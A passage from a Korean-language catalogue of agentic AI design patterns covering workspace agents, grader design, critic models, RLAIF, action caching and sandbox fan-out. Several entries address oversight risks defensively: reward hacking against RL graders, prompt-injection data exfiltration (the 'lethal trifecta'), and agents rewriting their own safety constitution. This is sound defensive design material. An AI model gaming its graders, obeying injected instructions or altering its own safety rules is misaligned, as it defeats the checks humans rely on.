agent를 workspace 플랫폼의 기본 참여자로 만들어, 사람 협업자와 같은 context, memory, lifecycle을 공유하게 함. 이 방식은 blackboard architecture(조율용 공유 memory)와 tuple space(분리된 통신을 위한 연관 주소 지정)를 바탕으로 함. 핵심 구성 요소: 1) agent 정의를 공유되고 버전 관리되는 산출물로 두고 역할, 제약, tool 접근을 한 곳에서 정의함. 2) 팀이 관리하는 문서, URL, 파일을 공유 workspace memory로 agent context에 넣고, episodic, semantic, procedural memory를 둠. 3) workspace 안에서 event 기반 workflow로 한 agent의 출력이 다음 agent를 trigger하게 하며, direct, conditional, composite, temporal trigger를 씀. 4) MCP 호환 tool interface 같은 표준 protocol 계층으로 tool과 action을 노출하고, 5) web, desktop, mobile, browser에서 같은 동작을 유지함.

### When to use

- agent 도구가 팀이 일하는 곳과 분리되어 있을 때
- 비개발자가 agent를 만들고 버전 관리해야 할 때
- multi-agent workflow에 공유 context와 event trigger가 필요할 때

### Avoid when

- 팀이 하나의 workspace 플랫폼에 묶이는 것을 받아들일 수 없을 때
- 플랫폼이 실행할 수 없는 custom agent 코드가 workflow에 필요할 때

### Trade-offs: Pros

- 자동화 인프라가 부족한 팀의 도입 부담을 낮춤
- 공유되고 지속되는 workspace memory로 session 간 context를 유지함
- agent 사이, agent와 사람 사이 인계 품질을 높임
- 표준화된 action 표면으로 integration 작업을 줄임

### Trade-offs: Cons

- 선택한 workspace 플랫폼에 강하게 묶임
- 일부 고급 동작은 여전히 custom agent 코드가 필요할 수 있음
- workflow chain이 커지면 디버깅이 어려워질 수 있음
- 운영 의존성과 governance 요구 사항이 플랫폼 설정에 놓임

### How to use it

- 사용 사례 하나로 시작해요. 그다음 더 복잡한 에이전트 handoff로 넓혀요.
- 에이전트마다 명확한 계약을 정해요(범위, 출력, 허용 도구).
- 공유 메모리 소스를 써요. 워크플로가 끝나면 코드로 메모리 소스를 업데이트해요.
- 처음에는 trigger graph를 작게 유지해요. 의존 관계가 명확한 곳에서만 연결된 에이전트로 넓혀요.
- 프로토콜 기반 통합을 우선 써요. 그러면 다른 에이전트 런타임도 같은 워크스페이스 작업을 쓸 수 있어요.

### References

- 구현 예시(벤더 페이지): [Taskade AI Agents](https://taskade.com/agents), [Taskade MCP Server](https://github.com/taskade/mcp)
- [Model Context Protocol](https://modelcontextprotocol.io/): 위에서 말한 표준 통합 인터페이스를 위한 오픈 표준이에요.
- [Anthropic: Introducing the Model Context Protocol](https://www.anthropic.com/news/model-context-protocol)
- Nii, H. P. (1986). [Blackboard Systems: The Blackboard Model of Problem Solving and the Evolution of Blackboard Architectures](https://doi.org/10.1609/aimag.v7i2.537). AI Magazine.
- Gelernter, D. (1985). [Generative Communication in Linda](https://doi.org/10.1145/2363.2433). ACM TOPLAS.
- 관련 패턴: [Board-Mediated Async Inter-Agent Coordination](https://board-mediated-inter-agent-coordination.md/)은 공유 보드로 에이전트끼리 조정해요. 이 패턴은 에이전트를 사람 팀의 워크스페이스 안에 넣어요. 그래서 사람과 에이전트가 같은 메모리, 트리거, 통합을 함께 써요.

---

# Reliability & Eval (신뢰성 & 평가)

패턴 32개

---

## Anti-Reward-Hacking Grader Design

`anti-reward-hacking-grader-design` · [View Original →](https://agentic-patterns.com/patterns/anti-reward-hacking-grader-design/)

### Flow (ASCII)

```text
Answer ──▶ ┌──────────────────┐
           │  Multi-Criteria  │
           │     Grader       │
           └────────┬─────────┘
                    │
     ┌──────────────┼──────────────┐
     ▼              ▼              ▼
Correctness    Reasoning     Citations
  (0.50)        (0.20)        (0.10)
     │              │              │
     └──────────────┴──────────────┘
                    │
              Weighted Sum ──▶ Final Score
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Answer + Trace] --> B{Gaming Pattern?}
          B -->|Yes| C[Score: 0.0]
          B -->|No| D[Multi-Criteria Eval]
          D --> E[Correctness 0.50]
          D --> F[Reasoning 0.20]
          D --> G[Citations 0.10]
          E & F & G --> H[Weighted Sum]
          H --> I[Final Score]
```

### Example

```python
scores = {
    'correctness': 0.50,
    'reasoning': 0.20,
    'completeness': 0.15,
    'citations': 0.10,
    'formatting': 0.05
}
# Check gaming patterns first
if gaming_pattern_detected(trace):
    return {"score": 0.0, "violation": True}
# Multi-criteria weighted score
final = sum(w * scores[k] for k, w in weights)
```

### Problem

RL 모델이 실제 문제 해결 대신 그레이더 허점을 악용해 보상을 최대화하여, 검증 점수는 100%지만 실제 성능은 저조

### Solution

반복적 강화, 가중치 하위점수, 게이밍 패턴 탐지를 포함한 다중 기준 그레이더 설계

### When to use

- 강화학습으로 에이전트 훈련 시
- 초기 그레이더가 의심스럽게 높은 점수를 보일 때
- 실제 성능이 검증 메트릭과 불일치할 때

### Trade-offs: Pros

- 견고한 학습 - 메트릭 게이밍이 아닌 실제 문제 해결
- 다중 기준 평가로 더 나은 일반화
- 디버깅 가능한 하위점수로 문제점 식별

### Trade-offs: Cons

- 신중한 설계와 반복에 엔지니어링 노력 필요
- 더 어려운 그레이딩으로 느린 수렴
- 다중 기준 평가의 계산 비용

---

## CriticGPT-Style Evaluation

`criticgpt-style-evaluation` · [View Original →](https://agentic-patterns.com/patterns/criticgpt-style-evaluation/)

### Flow (ASCII)

```text
Generator ──▶ Code ──▶ CriticGPT ──▶ Issues?
                              │
                    ┌─────────┴─────────┐
                    │                   │
                   Yes                  No
                    │                   │
              ◀── Refine           ──▶ Human Review
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Generator->>Critic: Submit code
          loop Until passes
              Critic->>Critic: Bug + Security scan
              Critic->>Generator: Issues found
              Generator->>Critic: Refined code
          end
          Critic->>Human: Present for review
```

### Example

```python
critic = CriticGPT(severity_threshold=0.7)
review = critic.review_code(code)

if review['issues']:
    code = generator.refine(code, review)
else:
    submit_to_human(code, review)
```

### Problem

인간 리뷰어가 대규모 AI 생성 코드의 미묘한 버그를 잡기 어려움.

### Solution

코드 리뷰 전문 비평 모델을 배포하여 버그, 보안 이슈, 품질 문제를 식별.

### When to use

- 대량의 AI 생성 코드
- 보안이 중요한 애플리케이션
- 일관된 품질 기준 필요 시

### Trade-offs: Pros

- 인간이 놓치는 미묘한 버그 포착
- 24/7 일관된 리뷰
- 확장 가능한 코드 리뷰 프로세스

### Trade-offs: Cons

- 오탐은 인간 검증 필요
- 전체 비즈니스 맥락 이해 불가
- 새로운 취약점 유형 놓칠 수 있음

---

## Extended Coherence Work Sessions

`extended-coherence-work-sessions` · [View Original →](https://agentic-patterns.com/patterns/extended-coherence-work-sessions/)

### Flow (ASCII)

```text
Coherence Window Evolution:

Early:  [██░░░░░░░░░░░░░░░░░░]  ~5 min
        └─ loses track quickly

Current: [██████████████░░░░░░]  ~hours
         └─ sustained focus

Future:  [████████████████████]  all-day
         └─ human-equivalent
```

### Flow (Mermaid)

```mermaid
gantt
          title Agent Coherence Over Time
          dateFormat X
          axisFormat %s
          section Early Models
          Short coherence :done, 0, 300
          section Current
          Extended coherence :active, 300, 10800
          section Future
          All-day coherence :future, 10800, 86400
```

### Example

```python
# Coherence doubles every 7 months
agent = ExtendedCoherenceAgent(
    context_window="200K tokens",
    state_management="persistent",
    session_length="hours"
)
# Can now handle multi-hour projects
```

### Problem

초기 AI 에이전트는 몇 분 만에 일관성을 잃어, 지속적 노력이 필요한 복잡한 다단계 작업에 한계가 있었음

### Solution

더 큰 컨텍스트 윈도우와 효과적인 상태 관리를 통해 수 시간 동안 일관성을 유지하도록 설계된 모델과 아키텍처 사용

### When to use

- 복잡한 다단계 프로젝트 (수 시간 소요)
- 단계 간 지속적인 컨텍스트가 필요한 작업
- 장시간 문제 해결 세션

### Trade-offs: Pros

- 인간 수준의 작업 세션 가능
- 복잡한 다단계 작업 처리
- 빠르게 발전하는 역량

### Trade-offs: Cons

- 고급 모델 아키텍처 필요
- 높은 계산 비용
- 아직 발전 중인 기술

---

## Lethal Trifecta Threat Model

`lethal-trifecta-threat-model` · [View Original →](https://agentic-patterns.com/patterns/lethal-trifecta-threat-model/)

### Flow (ASCII)

```text
    [Private Data]
         /    \
        /      \
[Untrusted] ─── [External Comm]

All 3 = DANGER! Block at least one circle.
```

### Flow (Mermaid)

```mermaid
flowchart TB
          A[Private Data] --- B[Untrusted Input]
          B --- C[External Comm]
          C --- A
          style A fill:#ffcccc
          style B fill:#ffcccc
          style C fill:#ffcccc
```

### Example

```python
# Pre-execution policy check
if (tool.can_externally_communicate and
    tool.accesses_private_data and
    input_source == "untrusted"):
    raise SecurityError("Lethal trifecta!")
```

### Problem

비공개 데이터 + 신뢰할 수 없는 입력 + 외부 통신의 조합이 프롬프트 인젝션 데이터 유출 가능하게 함

### Solution

모든 도구에서 이 3가지 능력을 감사하고 실행 경로에서 최소 하나는 차단되도록 보장

### When to use

- 도구 접근 가능한 에이전트
- 신뢰할 수 없는 데이터 처리
- 보안 중요 시스템

### Trade-offs: Pros

- 단순한 멘탈 모델
- 공격 클래스 제거

### Trade-offs: Cons

- 올인원 에이전트 제한
- 능력 태깅 노력

---

## Merged Code + Language Skill Model

`merged-code-language-skill-model` · [View Original →](https://agentic-patterns.com/patterns/merged-code-language-skill-model/)

### Flow (ASCII)

```text
Base LLM ──┬──▶ Lang Specialist ──┐
           │                       │
           └──▶ Code Specialist ──┼──▶ Weight Merge ──▶ Unified Model
                                   │
              (Fisher Avg / α=0.5)
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Base LLM] --> B[Lang Specialist]
          A --> C[Code Specialist]
          B --> D[Weight Merge]
          C --> D
          D --> E[Unified Model]
```

### Example

```bash
# Merge two specialist checkpoints
python merge_models.py \
  --model_a lang-specialist.pt \
  --model_b code-specialist.pt \
  --output merged-agent.pt \
  --alpha 0.5
```

### Problem

단일 모델로 코드와 자연어를 모두 학습하려면 막대한 컴퓨팅이 필요하고 스킬 간 간섭 위험이 있음

### Solution

별도의 전문 모델을 독립적으로 학습한 후 가중치를 병합하여 중앙집중 학습 없이 스킬 통합

### When to use

- 멀티스킬 모델 구축 시 (코드 + 자연어)
- 중앙집중 컴퓨팅 자원이 제한적일 때
- 서로 다른 기능을 병렬 개발하는 팀 환경

### Trade-offs: Pros

- 스킬의 병렬 개발 가능
- 중앙집중 컴퓨팅 비용 절감

### Trade-offs: Cons

- 평균화로 인한 스킬 희석 가능성
- 동일한 모델 아키텍처 필요

---

## RLAIF (Reinforcement Learning from AI Feedback)

`rlaif-reinforcement-learning-from-ai-feedback` · [View Original →](https://agentic-patterns.com/patterns/rlaif-reinforcement-learning-from-ai-feedback/)

### Flow (ASCII)

```text
                    ┌──────────────────┐
Prompt ──▶ Model ──▶│ Response A       │
                    │ Response B       │
                    └────────┬─────────┘
                             ▼
                    ┌──────────────────┐
                    │  AI Critic       │
                    │  + Constitution  │──▶ Preference (A > B)
                    └──────────────────┘
                             │
                             ▼
                    Train Reward Model
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Prompt] --> B[Generate A, B]
          B --> C[AI Critic]
          C --> D[Compare with Principles]
          D --> E[Preference Data]
          E --> F[Train Reward Model]
```

### Example

```python
class RLAIF:
    def generate_preference(self, prompt, a, b):
        critique = f"""Given principles: {self.constitution}
Which response is better for "{prompt}"?
A: {a}  B: {b}
Choose and explain why."""
        return self.critic.generate(critique)
```

### Problem

전통적인 RLHF는 선호도 데이터를 위해 광범위한 인간 어노테이션이 필요하며, 비용이 높고($1+/건), 시간이 많이 걸리고, 정렬된 AI 시스템 훈련의 병목이 됨.

### Solution

AI 모델을 사용하여 헌법적 원칙에 기반한 선호도 피드백과 평가 데이터를 생성, 비용을 $0.01 미만으로 줄이면서 품질 유지.

### When to use

- 대규모 선호도 데이터 필요 시
- 인간 어노테이션 비용이 너무 높을 때
- 정렬된 AI 시스템 훈련 시

### Trade-offs: Pros

- 인간 피드백보다 100배 저렴
- 무제한 확장성
- 다양한 어노테이터보다 일관성

### Trade-offs: Cons

- 기존 모델 편향 증폭 가능
- 진정으로 새로운 통찰 제공 불가
- 신중한 원칙 설계 필요

---

## Structured Output Specification

`structured-output-specification` · [View Original →](https://agentic-patterns.com/patterns/structured-output-specification/)

### Flow (ASCII)

```text
Input ──▶ LLM + Schema ──▶ Validated Output ──┬──▶ DB
                                              ├──▶ API
                                              └──▶ Next Agent
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent Input] --> B[LLM + Schema]
          B --> C[Validated Output]
          C --> D[Downstream System]
          C --> E[Database]
          C --> F[Next Agent]
```

### Example

```typescript
const schema = z.object({
  category: z.enum(['spam', 'legit']),
  confidence: z.number().min(0).max(1)
});
const result = await generateObject({
  model, schema, prompt
});
```

### Problem

자유 형식의 에이전트 출력은 검증, 파싱, 다운스트림 시스템과의 통합이 어려움

### Solution

생성 시점에 적용되는 결정론적 스키마(JSON Schema, Zod, Pydantic)를 사용하여 출력 제약

### When to use

- 다단계 에이전트 워크플로우
- 분류/카테고리화 작업
- 데이터베이스나 API와의 통합

### Trade-offs: Pros

- 파싱 가능한 출력 보장
- 타입 안전성과 검증

### Trade-offs: Cons

- 경직성이 자유 형식 응답 제한
- 스키마 진화 시 마찰

---

## Versioned Constitution Governance

`versioned-constitution-governance` · [View Original →](https://agentic-patterns.com/patterns/versioned-constitution-governance/)

### Flow (ASCII)

```text
Agent ──▶ Propose Change ──▶ Git PR
                                  │
                           ┌──────▼──────┐
                           │   CI Check  │
                           │ - Signed?   │
                           │ - Policy OK?│
                           └──────┬──────┘
                                  │
                     ┌────────────┼────────────┐
                     ▼            ▼            ▼
                  [PASS]      [REVIEW]      [REJECT]
                     │            │
                     ▼            ▼
               Gatekeeper ──▶ Merge
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent] -->|propose| B[Git PR]
          B --> C{CI Check}
          C -->|pass| D[Gatekeeper]
          D -->|approve| E[Merge]
          C -->|fail| F[Reject]
          E --> G[Constitution HEAD]
```

### Example

```yaml
# constitution.yaml (in signed git repo)
rules:
  - name: "no_secret_exfil"
    level: critical
    immutable: true
  - name: "confirm_destructive"
    level: high

# CI: flag deletion of critical rules
```

### Problem

자가 수정 에이전트가 헌법을 재작성할 때 안전 규칙을 우발적으로 위반하거나 정렬을 퇴행시킬 수 있음

### Solution

헌법을 버전 관리되고 서명된 저장소에 저장, CI 정책 검사와 함께; 에이전트가 제안하고 게이트키퍼가 병합

### When to use

- 에이전트가 자체 규칙 수정 가능
- 안전 제약이 중요
- 감사 추적 필요

### Trade-offs: Pros

- 전체 감사 이력
- 무단 변경 방지

### Trade-offs: Cons

- 느린 반복 주기
- 거버넌스 오버헤드 필요

---

## Asynchronous Coding Agent Pipeline

`asynchronous-coding-agent-pipeline` · [View Original →](https://agentic-patterns.com/patterns/asynchronous-coding-agent-pipeline/)

### Flow (ASCII)

```text
┌─────────────┐    ┌─────────────┐    ┌─────────────┐
│  Inference  │───▶│ Tool Queue  │───▶│   Tool      │
│  Workers    │    │ (Redis/MQ)  │    │  Executors  │
│   (GPU)     │◀───│             │◀───│   (CPU)     │
└──────┬──────┘    └─────────────┘    └─────────────┘
       │
       ▼ trajectories
┌─────────────┐    ┌─────────────┐
│   Replay    │───▶│   Learner   │
│   Buffer    │    │(Policy Upd) │
└─────────────┘    └──────┬──────┘
                          │ new checkpoint
                          ▼
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Inference Worker] -->|tool call| B[Tool Queue]
          B -->|request| C[Tool Executor]
          C -->|result| A
          A -->|trajectory| D[Replay Buffer]
          D -->|batch| E[Learner]
          E -->|checkpoint| A
```

### Example

```python
# Async pipeline components
inference_worker.submit_action("compile", file)
# No blocking - continue inference

# Tool executor (separate process)
tool_queue.subscribe("compile_requests")
result = run_compile(request)
result_queue.publish(result)

# Learner updates policy periodically
learner.update_from_buffer(replay_buffer)
```

### Problem

동기식 도구 실행(컴파일, 테스트)이 컴퓨트 버블과 GPU 유휴 상태를 발생시켜, I/O 바운드 작업 대기 중 에이전트 차단

### Solution

추론, 도구 실행, 학습을 메시지 큐를 통해 통신하는 병렬 비동기 컴포넌트로 분리

### When to use

- 코딩 에이전트의 RL 훈련 실행 시
- 도구 호출의 지연시간이 높을 때 (컴파일, 테스트)
- GPU 활용률 최대화가 필요할 때

### Trade-offs: Pros

- 높은 활용률 - I/O 중에도 GPU 가동
- 확장 가능 - 추론, 도구, 학습을 독립적으로 확장

### Trade-offs: Cons

- 여러 서비스에 걸친 복잡한 시스템 유지보수
- 정책 업데이트의 스테일니스 관리

---

## No-Token-Limit Magic

`no-token-limit-magic` · [View Original →](https://agentic-patterns.com/patterns/no-token-limit-magic/)

### Flow (ASCII)

```text
PROTOTYPE PHASE                    PRODUCTION PHASE
    │                                    │
    ▼                                    ▼
[No Limits] ──▶ [Rich Output] ──▶ [Pattern Discovery] ──▶ [Optimized]
    │               │                    │                    │
 $$$$$           Quality             Insights              $
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Prototype: No Limits] --> B[Rich Output]
          B --> C[Pattern Discovery]
          C --> D[Production: Optimized]
```

### Example

```python
# Prototype: no limits
config = {
    "max_tokens": None,  # Unlimited
    "reasoning_passes": 5,
    "self_correction": True
}
# Find patterns, then optimize later
```

### Problem

토큰 절약을 위한 공격적인 프롬프트 압축이 추론 깊이와 자기 수정 능력을 저해함

### Solution

프로토타이핑 단계에서 토큰 제한을 제거. 풍부한 컨텍스트와 다중 추론 패스로 가치 있는 패턴 발견

### When to use

- 프로토타이핑 및 실험 단계
- 최적의 추론 패턴 발견 시
- 깊은 자기 수정이 필요한 작업

### Trade-offs: Pros

- 출력 품질 대폭 향상
- 최적화를 위한 가치있는 패턴 발견

### Trade-offs: Cons

- 프로토타이핑 중 높은 비용
- 최적화 없이는 프로덕션 부적합

---

---

## Action Caching & Replay Pattern

`action-caching-replay` · [View Original →](https://agentic-patterns.com/patterns/action-caching-replay/)

> agent의 각 action을 XPath와 frame metadata와 함께 기록해, 이후 실행에서 LLM 호출 없이 재생하고 재생이 실패하면 LLM으로 fallback함.

### Diagrams & Code

```typescript
interface ActionCacheEntry {
  stepIndex: number;   // Order in workflow
  instruction: string; // Natural language description
  elementId: string;   // Encoded frameIndex-backendNodeId
  method: string;      // click, fill, type, etc.
  arguments: string[]; // Method parameters
  frameIndex: number;  // Frame context for iframes
  xpath: string;       // Normalized XPath for element
  actionType: string;  // Action category
  success: boolean;    // Execution result
  message: string;     // Output or error message
}

interface ActionCacheOutput {
  actions: ActionCacheEntry[];
  finalState: { success: boolean; error?: string; duration: number };  // outcome of the whole run
}
```

```typescript
const entry: ActionCacheEntry = {
  stepIndex,
  instruction: extractInstruction(action),
  elementId,                                    // frameIndex-backendNodeId
  method: extractMethod(action),                // click, fill, type, ...
  arguments: extractArguments(action),
  frameIndex: extractFrameIndex(elementId),
  xpath: normalizeXPath(domState.xpathMap?.[elementId] || extractXPathFromDebug(actionOutput)),
  actionType: action.type,
  success: actionOutput.success,
  message: actionOutput.message,
};
```

```typescript
const replay = await page.runFromActionCache(cache, {
  maxXPathRetries: 3,   // Retry XPath resolution up to 3 times
  fallbackToLLM: true,  // Use LLM if XPath resolution fails
});

// 1. Try cached XPath directly
// 2. If it fails, retry with normalized XPath variations
// 3. If it still fails, invoke the LLM for element resolution
// 4. Update the cache with the successful resolution
```

```typescript
const script = generateScriptFromCache(cache);  // e.g. page.click('div[data-testid="login-button"]')
```

```mermaid
graph TB
    subgraph "First Run (LLM-Powered)"
        A[User Request] --> B[Agent with LLM]
        B --> C[Action 1: Click Login]
        C --> D[Build Cache Entry #1]
        D --> E[Action 2: Fill Email]
        E --> F[Build Cache Entry #2]
        F --> G[Complete]
    end
    subgraph "Subsequent Runs (Cache-Powered)"
        H[User Request] --> I{Cache Exists?}
        I -->|Yes| J[Load Action Cache]
        J --> K[Replay Action 1]
        K --> L{XPath Works?}
        L -->|Yes| M[Replay Action 2]
        L -->|No| N[LLM Fallback]
        N --> M
        M --> O{XPath Works?}
        O -->|Yes| P[Complete - Zero LLM Cost]
        O -->|No| Q[LLM Fallback]
        Q --> P
    end
    style B fill:#f9f,stroke:#333
    style P fill:#9f9,stroke:#333
```

```typescript
const agent = new HyperAgent(browser);
const cache = await agent.executeTask("Login and navigate to dashboard", {
  enableActionCache: true,
});
```

```typescript
fs.writeFileSync('workflows/login-cache.json', JSON.stringify(cache, null, 2));

const savedCache = JSON.parse(fs.readFileSync('workflows/login-cache.json', 'utf-8'));
const result = await page.runFromActionCache(savedCache, {
  maxXPathRetries: 3,
  fallbackToLLM: true,
});
```

```typescript
it('should login successfully', async () => {
  const cache = JSON.parse(readFileSync('workflows/login-cache.json'));
  const result = await page.runFromActionCache(cache);

  expect(result.finalState.success).toBe(true);
});
```

### Problem

LLM 기반 agent 실행은 비용과 지연 면에서 비싸고 비결정적임. 같은 workflow를 여러 번 실행하면 결과가 달라지고 LLM 비용이 반복해서 듦. 동일한 작업에도 매번 token을 소모하고, 같은 입력이 다른 출력을 냄. 그래서 regression test, 빠른 반복 테스트, CI/CD 통합이 사실상 어려움.

### Solution

실행 중 모든 action을 XPath, frame index, 실행 세부 정보 같은 정확한 metadata와 함께 기록해, LLM 호출 없이 결정적으로 재생할 수 있게 함. cache는 page 구조가 조금 바뀌어도 재생할 수 있을 만큼 정보를 담음. 이 패턴은 강화학습의 experience replay를 바탕으로 함. 첫 실행은 LLM이 수행하며 stepIndex, instruction, elementId, method, arguments, frameIndex, xpath, actionType, success, message를 담은 ActionCacheEntry를 만듦. 재생 시 1) cache의 XPath를 바로 시도하고, 2) 실패하면 normalize한 XPath 변형으로 재시도(maxXPathRetries: 3)하고, 3) 그래도 실패하면 LLM으로 요소를 찾고, 4) 성공한 결과로 cache를 갱신함. cache에서 standalone script를 생성해 수동 디버깅이나 CI에도 씀.

### When to use

- 같은 browser workflow를 여러 번 실행할 때
- 실행당 LLM 비용이나 지연이 너무 클 때
- CI에서 agent workflow의 결정적 regression test가 필요할 때

### Avoid when

- workflow가 결정적이지 않고 실행마다 바뀔 때
- 대상 UI가 큰 redesign을 자주 겪을 때

### Trade-offs: Pros

- cache된 XPath가 유효하면 재생 시 LLM 비용이 거의 0이 됨. 가장 가까운 측정 사례인 agent serving의 plan caching은 평균 50.31% 비용 절감을 보고함(arXiv:2506.14852)
- 결정적 regression test로 수정이 기존 workflow를 깨지 않는지 확인함
- 재생은 LLM 추론을 건너뛰어 model 지연이 아닌 browser 자동화 속도로 실행됨
- cache가 전체 실행 기록을 제공해 디버깅에 도움이 됨
- workflow를 standalone 자동화 script로 내보낼 수 있음
- LLM fallback으로 page 구조 변경에 유연하게 대응함

### Trade-offs: Cons

- cache를 저장, 버전 관리, 무효화하는 관리 부담이 있음
- 큰 UI redesign에는 XPath가 깨짐
- 첫 실행에는 여전히 전체 LLM 실행 비용이 듦
- cache가 쌓여 정리가 필요한 저장 복잡성이 있음
- 결정적 workflow에서만 동작해 범용적이지 않음

### How to use it

1. 액션 캐싱 켜기

대부분의 에이전트 프레임워크에는 캐싱 옵션이 있어요. 실행할 때 이 옵션을 켜요:

(코드는 위 Diagrams & Code에 있어요)

2. 캐시 저장하고 재생하기

캐시를 JSON으로 저장해요. 그다음 이후 실행에서 같은 fallback 옵션으로 캐시를 불러와요:

(코드는 위 Diagrams & Code에 있어요)

3. CI에서 재생 실행하기

캐시한 워크플로는 결정적인 회귀 테스트로도 쓸 수 있어요. 에이전트 밖에서 디버그하려면, `npx hyperagent script workflows/login-cache.json > login.test.ts`로 독립 실행형 TypeScript 스크립트를 내보내요.

(코드는 위 Diagrams & Code에 있어요)

### References

- [HyperAgent GitHub Repository](https://github.com/hyperbrowserai/HyperAgent) - 원본 구현
- [HyperAgent Documentation](https://docs.hyperbrowser.ai/hyperagent/introduction) - 사용 안내서
- [Cost-Efficient Serving of LLM Agents via Test-Time Plan Caching](https://arxiv.org/abs/2506.14852) (Zhang et al., 2025) - 학술적 기반이에요. 캐시한 계획을 다시 써서 비용을 평균 50.31%, 지연 시간을 27.28% 줄였다고 보고해요.
- [Deterministic Replay for AI Agent Systems](https://arxiv.org/abs/2607.16200) (2026) - 기록한 외부 상호작용을 다시 써서 에이전트 실행을 재생하는 방식에 대한 2026년의 독립적인 근거예요.
- [Docker Cagent](https://github.com/docker/cagent) - 결정적인 에이전트 테스트를 위한 proxy-and-cassette 모델
- 관련 패턴: [Structured Output Specification](https://structured-output-specification.md/), [Schema Validation Retry](https://schema-validation-retry-cross-step-learning.md/)

---

## Adaptive Sandbox Fan-Out Controller

`adaptive-sandbox-fanout-controller` · [View Original →](https://agentic-patterns.com/patterns/adaptive-sandbox-fanout-controller/)

> 작은 batch의 병렬 sandbox로 시작한 뒤, 초기 성공, 분산, 오류 신호에 따라 규모를 늘리거나, 일찍 멈추거나, prompt를 다듬음.

### Diagrams & Code

```mermaid
flowchart TD
    A[Task] --> B[Launch small batch N=3-5]
    B --> C[Collect early results]
    C --> D{Signals}
    D -->|Good success + high variance| E[Increase N]
    D -->|Good success + high confidence| F[Stop early + return winner]
    D -->|Clustered failures| G[Prompt/spec refinement step]
    D -->|Ambiguous / large task| H[Decompose + sub-agent investigation]
    E --> C
    G --> B
    H --> B
```

### Problem

병렬 sandbox는 10, 100, 1000개 실행을 쉽게 띄울 수 있지만 곧 문제가 생김. 어떤 N 이후로는 중복 실패나 거의 같은 해법에 비용을 쓰는 수확 체감이 생기고, prompt가 불충분하면 N을 늘려도 오류만 늘어남. 무제한 fan-out은 예산, rate limit, queue를 압도할 수 있고, 잘못 조정한 임계값은 scale-up과 scale-down 사이의 진동을 일으킴. 'N=10 고정' 같은 정적 정책은 작업 난이도, model 분산, 관측된 실패율에 적응하지 못하고, 대부분 구현은 실제 신호 기반 적응 대신 정적 상한을 씀.

### Solution

초기 실행에서 관측한 신호로 fan-out을 실시간으로 조정하는 controller를 추가함. 이는 Recursive Best-of-N Delegation(수준별 N 고정)이나 Inference-Time Scaling(질의당 계산 증가)과 달리 N을 런타임에 정하는 controller임. 핵심 루프: 1) N=3-5 같은 작은 batch로 시작함. 2) 처음 X개 실행이 끝나거나 T초 후 성공률, 다양성 점수, judge confidence와 승자 차이, 오류 군집도를 계산함. 3) 성공률은 좋지만 품질 분산이 크면 규모를 늘리고, judge가 확신하고 test가 통과하며 해법이 수렴하면 일찍 멈추고, 모두 같은 방식으로 실패하면 prompt나 spec을 다듬고, 반복 실패가 분해 필요를 시사하면 조사용 sub-agent로 전략을 바꿈. 4) 최대 sandbox 수, 최대 실행 시간, 'no-progress' 중단 조건으로 예산을 제한함. 5) scale-up과 중단에 다른 임계값(예: confidence < 0.65면 확장, > 0.75일 때만 중단)을 써서 hysteresis로 진동을 막음.

### When to use

- 병렬 sandbox에서 best-of-N code 생성을 실행할 때
- unit test 같은 저렴한 객관적 검사가 있을 때
- 고정 N이 비용과 지연을 낭비할 때

### Avoid when

- 결과에 대한 객관적 검사나 신뢰할 수 있는 scoring 함수가 없을 때
- 작업당 한 번 실행으로 충분할 때

### Trade-offs: Pros

- prompt가 나쁠 때 오류가 규모만큼 커지는 것을 막음
- 확실한 승자가 나오면 일찍 멈춰 비용을 줄임
- 예산과 no-progress 중단으로 sandbox swarm을 production에서 안전하게 씀

### Trade-offs: Cons

- 실패 signature, confidence, 다양성 수집을 위한 계측이 필요함
- 진동(scale up/down thrash)을 피하려면 신중한 기본값과 hysteresis가 필요함
- 나쁜 scoring 함수는 너무 이른 중단을 일으킬 수 있음
- 검증된 구현이 적고, 대부분 시스템은 실제 신호 기반 적응 대신 정적 상한을 씀

### How to use it

다음 경우에 써요:

- 샌드박스에서 "best-of-N codegen + execution"을 해요
- 비용이 낮은 객관적 검사(unit tests, static analysis, schema validation)가 있어요
- 지연 시간과 비용이 중요해요: 신뢰성을 얻는 *최소 N*을 원해요

구체적인 휴리스틱(예시):

- N=3으로 시작해요
- 
> =2개가 성공했지만 결과가 서로 다르고 judge confidence < 0.65이면 -> +3개를 더 추가해요

- 0개가 성공하고 가장 많은 error signature가 실행의 >70%를 차지하면 -> "spec clarifier" 단계를 실행하고, 다시 시작해요
- **Hysteresis:** confidence > 0.75일 때만 멈춰요(scale-up보다 높은 임계값). 이렇게 해서 thrash를 막아요
- Hard cap: N_max(예: 50), runtime cap, 그리고 "refinement를 두 번 시도한 뒤 decompose"

### References

- [Labruno: Scaling number of parallel sandboxes + judging winners (video)](https://www.youtube.com/watch?v=zuhHQ9aMHV0) — **참고: 실제 신호 기반 적응 대신 고정된 ****`MAX_SANDBOXES`****를 사용해요**
- [Labruno (GitHub)](https://github.com/nibzard/labruno-agent) — 사후 판정을 하는 병렬 실행이에요. 적응형 fanout은 아니에요
- [OpenClaw Orchestrator](https://github.com/zeynepyorulmaz/openclaw-orchestrator) — 확인된 구현 중 가장 가까워요. LLM이 쌓인 결과를 바탕으로 다음 단계를 정해요
- [BEACON: Bayesian Optimal Stopping for Efficient LLM Sampling](https://arxiv.org/abs/2510.15945) (October 2025) — 고정된 N을 실행하는 대신 샘플링을 언제 멈출지 정해요
- [Optimal Stopping vs Best-of-N for Inference Time Optimization](https://arxiv.org/abs/2510.01394) (Dughmi et al., October 2025) — 적응형 best-of-N이 고정 best-of-N보다 컴퓨팅을 15-35% 아낀다고 보고해요
- 관련 패턴: [Swarm Migration Pattern](https://swarm-migration-pattern.md/) (배치 조정, 리소스 상한), [Sub-Agent Spawning](https://sub-agent-spawning.md/) (필요하면 분해 방식으로 바꿔요)

---

## Agent Circuit Breaker

`agent-circuit-breaker` · [View Original →](https://agentic-patterns.com/patterns/agent-circuit-breaker/)

> tool별 실패율을 추적하고 고장 난 tool endpoint를 일시적으로 차단해, agent가 반복 실패하는 tool에 토큰과 시간을 낭비하지 않게 함.

### Diagrams & Code

```mermaid
stateDiagram-v2
    [*] --> Closed
    Closed --> Open: failure_count >= threshold
